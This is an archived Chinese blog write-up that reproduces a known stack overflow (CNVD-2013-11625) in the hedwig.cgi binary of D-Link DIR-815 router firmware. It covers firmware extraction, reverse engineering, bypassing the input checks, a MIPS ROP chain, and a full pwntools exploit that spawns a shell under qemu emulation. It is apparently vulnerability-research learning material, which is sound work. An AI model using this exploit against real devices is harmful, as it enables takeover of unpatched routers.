---
title: CNVD-2013-11625 DIR-815 栈溢出漏洞
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/06/11/CNVD-2013-11625%20%20DIR-815%20%E6%A0%88%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E
published_at: '2025-06-10'
archived_at: '2027-01-02'
category: 14-hardware-iot-ics
tags: []
summary: DIR-815 栈溢出漏洞复现前言这是我选择复现的第一个iot漏洞,总是对栈溢出有种特别的执念,有种学了一大圈又绕回来的感觉 同时这个固件也是Mips架构的,正好加强一下自己对mips的理解 官方的漏洞报告：DIR-815 |
  0 | 准备固件下载地址:下载 (需要挂梯子) binwalk安装：sudo apt ins...
license: 版权归原作者所有
content_hash: sha256:697c631442bd86d859ecd3ecb8415dbe31ab582b06f6faa5eaae4dd8a2eeec17
---

> **原文标题**：CNVD-2013-11625 DIR-815 栈溢出漏洞
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/06/11/CNVD-2013-11625%20%20DIR-815%20%E6%A0%88%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E>
> **发布日期**：2025-06-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# DIR-815 栈溢出漏洞复现

## 前言

这是我选择复现的第一个iot漏洞,总是对栈溢出有种特别的执念,有种学了一大圈又绕回来的感觉

同时这个固件也是Mips架构的,正好加强一下自己对mips的理解

官方的漏洞报告：[DIR-815](https://www.cnvd.org.cn/flaw/show/CNVD-2013-11625)

## | 0 | 准备

固件下载地址:[下载](https://legacyfiles.us.dlink.com/DIR-815/REVA/FIRMWARE/) (需要挂梯子)

binwalk安装：sudo apt install binwalk

sasquatch安装：<https://github.com/devttys0/sasquatch>

## | 1 | 固件提取

将下载的bin文件传送到虚拟机中,使用如下命令

```shell
binwalk -e --preserve-symlinks firmware_name
```

解包完成后进入文件夹

![1749635346568](./images/01.webp)

这个是一个完整的文件系统,

先找到官方漏洞报告中所说的hedwig.cgi文件，其路径为/htdocs/web/hedwig.cgi，通过find命令看一下：

![1749635448835](./images/02.webp)

发现这是一个指向上级目录中elf文件的软链接

![1749635509871](./images/03.webp)

我们将这个文件提取出来,顺便将/lib/中的libc文件也提取出来

此时便可以使用IDA对elf进行分析

## | 2 | 逆向分析

![1749635636376](./images/04.webp)

可以看到main函数会根据*argv字符串进入不同的解析函数,找到目标hedwigcgi_main

![1749635726634](./images/05.webp)

首先可以看到,请求方法必须为POST

![1749635778238](./images/06.webp)

然后进入cgibin_parse_request,这个函数会使用一参的函数指针对url进行处理

![1749635924176](./images/07.webp)

会提取出几个环境变量,这几个变量对和栈溢出关系不大,但是不能没有,留着后面再分析

![1749636021902](./images/08.webp)

然后走到sess_get_uid中

![1749636080524](./images/09.webp)

首先对cookie做提取,然后进入一个while(1)循环中

![1749636154473](./images/10.webp)

循环的作用是将cookie以”=”为界分割为两段,前一段存贮在v2结构体中,后一段存储在v4结构体中

![1749644522522](./images/11.webp)

然后比较第一部分是不是”uid”,如果是的话将第二部分拼接到a1中(a1为在main函数中通过sobj_new()创建的结构体,初始内容为空)

![1749644987741](./images/12.webp)

返回后,main函数调用了sprintf,没有检查cookie的长度,造成了第一次栈溢出,但是我们接着往下看会发现在两个检测后还有一个sprintf的栈溢出,且在这个过程中strings的内容是没有发生变化的.由于第二次栈溢出时sprintf的拼接方法第一次相差很大,所以我们需要绕过这两个检查,在第二次的溢出点精确控制返回地址.

### 条件绕过

#### 1.路径检查

```c
v7 = fopen("/var/tmp/temp.xml", "w");         // first check
if ( !v7 )
{
  v1 = "unable to open temp file.";
  goto LABEL_34;
}
```

第一个条件要求在文件系统中存在/var/tmp的路径,在实战(路由器中)肯定是存在这样的路径的,但是在我们的仿真固件中并没有这个路径,所以我们要在/var/路径下创造一个/tmp/的路径

![1749645678518](./images/13.webp)

#### 2.全局变量检查

```c
if ( !haystack )                              // second check
{
  v1 = "no xml data.";
  goto LABEL_34;
}
```

我们双击haystack,去寻找main对它的交叉引用

![1749645798137](./images/14.webp)

其中有四个交叉引用都是对haystack进行lw(加载)操作,只有一处是对它的sw(保存)

说明只有最后一处是对haystack的赋值

![1749645923225](./images/15.webp)

只要这个函数被调用,haystack就会被赋值,所以我们现在开始查找对这个函数的交叉引用

只发现了一处交叉引用,就是在先前的cgibin_parse_request中

那么我们就要仔细分析cgibin_parse_request的逻辑了

##### 对cgibin_parse_request逻辑的分析

我将此函数的一参命名为function_ptr,现在着重搜索关于这个参数的交叉引用

![1749646123372](./images/16.webp)

可以发现和function_ptr有关的部分在这个嵌套了if-else和while循环的代码块中

首先v9不能是-1,可以看到只要环境变量REQUEST_URI不为空就可以满足这个条件

h

![1749646228075](./images/17.webp)

这之后是从内存中取出一块硬编码的字符串和长度整形,和环境变量CONTENT_TYPE做比较,如果相同则可以更加靠近对function_ptr的交叉引用.

![1749646600274](./images/18.webp)

可以看到是将CONTENT_TYPE与字符串”application/“,以长度0xc做比较,如果比较成功,则v16=1

接着会以数组(&off_42C014)[3 * v16 - 1])的形式调用(&off_42C014)[2])的函数,这个函数是sub_403B10

![1749646670357](./images/19.webp)

a4是&v14[v17],即CONTENT_TYPE[0xc],环境变量未被比较的那部分,如果与”x-www-form-urlencoded”相同,则调用sub_402FFC(a1, a2, a3)

按照直觉,这里的比较应该需要成功,因为sub_402FFC(a1, a2, a3)的a1来自于sub_403B10的a1,也就是function_ptr

![1749646992985](./images/20.webp)

进入这个函数后,我们没有发现很直接的对function_ptr的交叉引用

但是调用了sub_402B40,它的参数是对sub_403B10中的int变量的取地址,那么它就有可能会访问到sub_403B10中的其他参数

我们接着往里面看

![1749647119695](./images/21.webp)

终于出现了对函数指针的调用,其中a1就是sub_403B10中的int变量的地址,果然它以此为基址,3为偏移进行了解引用

此时我们回到sub_403B10中观察几个变量的相对位置,会发现

![1749647246322](./images/22.webp)

(&v11)[3]刚刚好就是function_ptr的位置,终于我们找到了function_ptr的交叉引用

综上只要我们满足了CONTENT_TYPE=”application/“+”x-www-form-urlencoded”=”application/x-www-form-urlencoded”

就可以对haystack进行赋值,绕过检查

![1749647476494](./images/23.webp)

这就是我们最终需要利用的地方了

#### 3.POST_content内容的检查

![1749650119014](./images/24.webp)

在sub_402FFC中有对POST_content的内容的读取,读取后在sub_402B40(&v11, (int)buf, v8)中处理(`POST_content��读入了buf)

![1749650225521](./images/25.webp)

这里对POST_content的处理方式与对cookie的处理方式相似,也是初始化了两个结构体,将=前后的内容分别读入两个结构体

然后判断这两个结构体中的内容是否不为空

![1749650344608](./images/26.webp)

所以POST_content必须满足^(.+?)=(.+)$

## | 3 | 脚本编写

虽然我们可以直接通过IDA分析出溢出长度,但总归用gdb调试一下会更靠谱

首先我们将0x400个字符a(padding)放入一个payload文件中,然后写一个shell脚本

```shell
#!/bin/bash

INPUT="01=pwner"                                        #创建INPUT变量作为POST_content,满足^(.+?)=(.+)$
LEN=$(echo -n "$INPUT" | wc -c)                         #计算$INPUT的长度
cookie="uid=`cat payload`"                              #将cookie设置为uid={payload},payaload中是'a'*0x400

echo $INPUT | qemu-mipsel -L ./ -0 "hedwig.cgi" \       #通过管道符(|)将$INPUT作为POST_context传输给./htdocs/cgibin,并设置agrv[0]="hedwig.cgi"
  -E REQUEST_METHOD="POST" \                            #指定请求方式为POST
  -E CONTENT_LENGTH=$LEN \                              #设置LENTH环境变量
  -E CONTENT_TYPE="application/x-www-form-urlencoded" \ #设置CONTENT_TYPE环境变量为刚刚逆向分析得到的字符串
  -E HTTP_COOKIE=$cookie \                              #设置cookie环境变量为设置好的载荷
  -E REQUEST_URI="2333" \                               #设置REQUEST_URI环境变量为2333(只要不为空即可)
  -g 1234 \                                             #开发1234端口等待gdb连接
  ./htdocs/cgibin                                       #指定运行的elf为目标文件
```

此时我们在另一个端口开gdb连接1234端口,即可开始对./htdocs/cgibin进行远程调试

此时我们进入了调试界面

![1749651194872](./images/27.webp)

这个设备是没有开ALSR保护,所以libc固定,我们想要获取libc可以通过查询已经完成延迟绑定的got表计算libc_base

![1749651295789](./images/28.webp)

将其与libc中free的地址进行相减就可得到libc_base

然后将断点设置在hedwigcgi_main返回时,查看栈溢出情况,最终确定了payload的基本架构

```python
payload =b'0'*0x3cd
payload+= #s0
payload+= #s1
payload+= #s2
payload+= #s3
payload+= #s4
payload+= #s5
payload+= #s6
payload+= #s7
payload+= #$fp
payload+= #$ra
```

---

此处记录一些mips架构的相关知识

##### 函数特性

叶子函数

- 当一个函数内部,没有调用其他函数时,这个函数称为叶子函数
- 叶子函数的返回地址在被调用时便存储在$ra中,函数返回时 直接通过jr $ra跳回

非叶子函数

- 当一个函数调用了其他函数时,这个函数称为非叶子函数
- 非叶子函数的返回地址通过sw被存贮在栈上,在函数返回时会通过lw操作将返回地址弹回$ra,再jr $ra返回
- 只有非叶子函数可以通过栈溢出覆盖返回地址

相似的,如果某些函数在调用过程中使用了$ *寄存器,它也会先通过sw操作将这些寄存器原本的值存在栈上,在返回时lw恢复寄存器的值

所以通过栈溢出我们不仅可以控制返回地址,还可以控制大量的寄存器

##### 流水线指令集特性

- 在 MIPS 架构中，当你执行一条 跳转（如 j / jalr）或条件分支（如 beq / bne）指令时,**跳转/分支发生后，**仍然会执行紧接着的下一条指令（也就是那一行代码！），无论是否跳转成功！
- 在 MIPS 架构中，由于其支持 数据缓存（D-Cache） 和 指令缓存（I-Cache），这两个缓存是连个独立的,对内存的映射,当我们将shellcode写入栈中,数据缓存中的内容已经被更新成了我们写入的shellcode,但是指令缓存中的内容仍然是栈中原本的数据,如果此时就跳转会导致shellcode未被执行.保险起见,我们可以调用sleep函数给予这两个缓存足够的时间同步

![1749655578367](./images/29.webp)

##### mips架构下的rop

```shell
Arch:       mips-32-little
RELRO:      No RELRO
Stack:      No canary found
NX:         NX unknown - GNU_STACK missing
PIE:        No PIE (0x400000)
Stack:      Executable
RWX:        Has RWX segments
```

这是这个elf的保护,没有开启NX导致我们可以直接在栈上注入shellcode,但在跳转到shellcode前我们还要写一个ROP,包含了调用sleep使两个缓存同步以及跳转到shellcode上两步

###### MIPSROP

在IDA中有个十分好用的插件:[mipsrop](https://github.com/zhefox/MipsROPSeracher-python3)

比起ROPgadget寻找的速度更快,更灵活

按照README安装好后,我们进入IDA界面

![1749655920775](./images/30.webp)

先点击这个

![1749656006390](./images/31.webp)

再点击这个,此时mipsrop插件启动成功,我们可以在python栏中输入相关语法查找所需的gadget

我们的调用链为sleep(1)—>shellcode

我们首先需要做的是将$a0设置为1

此时使用以下指令寻找

![1749656432964](./images/32.webp)

可以找到将$a0设置为1的gadget,同时可以通过$s0继续跳转,由于我们可以控制大量的寄存器,所以我们仍然能通过控制$s0继续控制执行流

接下来我们就要调用sleep函数了,不过我们不能直接跳转过去,因为我们还没有设置返回地址($ra),我们需要寻找到一段能控制$ra且不能通过$ra进行跳转的gadget,将ROP布置在$ra中才能使执行流一直得到控制

![1749656790077](./images/33.webp)

我们可以通过$s2控制程序流,同时也可以控制$ra,我们将$s2设置为sleep的地址,在调用sleep时$ra会被sw在栈上

此时内存缓冲与指令缓冲同步完毕,我们需要将执行流跳转到栈上,此时的gadget可以通过mipsrop.stackfinder寻找

![1749657013799](./images/34.webp)

此时的$s0变成了栈上的地址,我们只需要通过调试在payload中合适的位置填充上shellcode,并寻找一个能跳转到$s0的gadget就可以执行shellcode了

![1749657152912](./images/35.webp)

由于本题使用的溢出函数是sprintf,存在\x00截断,所以shellcode可以直接使用pwntools生成的mips.sh()

## | 4 | EXP

### qemu-usr

```python
from pwn import *
context(os = 'linux', arch = 'mips')
base=0x3ff38000
context.arch='mips'
"""
shellcode =asm('''
    slti $a2, $zero, -1
    li $t7, 0x69622f2f
    sw $t7, -12($sp)
    li $t6, 0x68732f6e
    sw $t6, -8($sp)
    sw $zero, -4($sp)
    la $a0, -12($sp)
    slti $a1, $zero, -1
    li $v0, 4011
    syscall 0x40404
''')
"""
shellcode=asm(shellcraft.sh())
payload =b'0'*0x3cd
payload+=p32(0x407ffc08)   #s0
payload+=p32(base+0x3B8A8) #s1: (move $t9,$s2;lw $ra, 0x24($sp);lw $s1,0x20($sp);lw $s0,0x1c($sp);jr $t9)
payload+=p32(base+0x56BD0) #s2: sleep
payload+=b'a'*4 #s3
payload+=b'a'*4 #s4
payload+=b'a'*4 #s5
payload+=p32(base+0x530C8) #s6: (move $t9, $s0;jalr $t9)
payload+=b'a'*4 #s7
payload+=b'a'*4 #$fp
payload+=p32(base+0x57E50) #$ra: (li $a0, 1;move $t9, $s1;jalr $t9)
#===============================================================================
payload+=b'a'*0x18
payload+=p32(0x407ffc08)*3
payload+=p32(base+0x25604)#(addiu $s0, $sp,0x110;move $t9, $s6;jalr $t9)
#===============================================================================

payload+=b'a'*(0x200-0xec-4)+shellcode
payload=b"uid="+payload

post_content = b"zer00ne==pwner"
'''
io = process(b"""
    qemu-mipsel -L ./ \
    -0 "hedwig.cgi" \
    -E REQUEST_METHOD="POST" \
    -E CONTENT_LENGTH=11 \
    -E CONTENT_TYPE="application/x-www-form-urlencoded" \
    -E HTTP_COOKIE=\"""" + payload + b"""\" \
    -E REQUEST_URI="2333" \
    -g 1234 \
    ./htdocs/cgibin
""", shell=True)
'''
io = process(b"""
    qemu-mipsel -L ./ \
    -0 "hedwig.cgi" \
    -E REQUEST_METHOD="POST" \
    -E CONTENT_LENGTH=11 \
    -E CONTENT_TYPE="application/x-www-form-urlencoded" \
    -E HTTP_COOKIE=\"""" + payload + b"""\" \
    -E REQUEST_URI="aa" \
    ./htdocs/cgibin
""", shell = True)

io.send(post_content)
io.interactive()
```

顺利开启shell

![1749716261430](./images/36.webp)

### qemu-system

[正在施工]
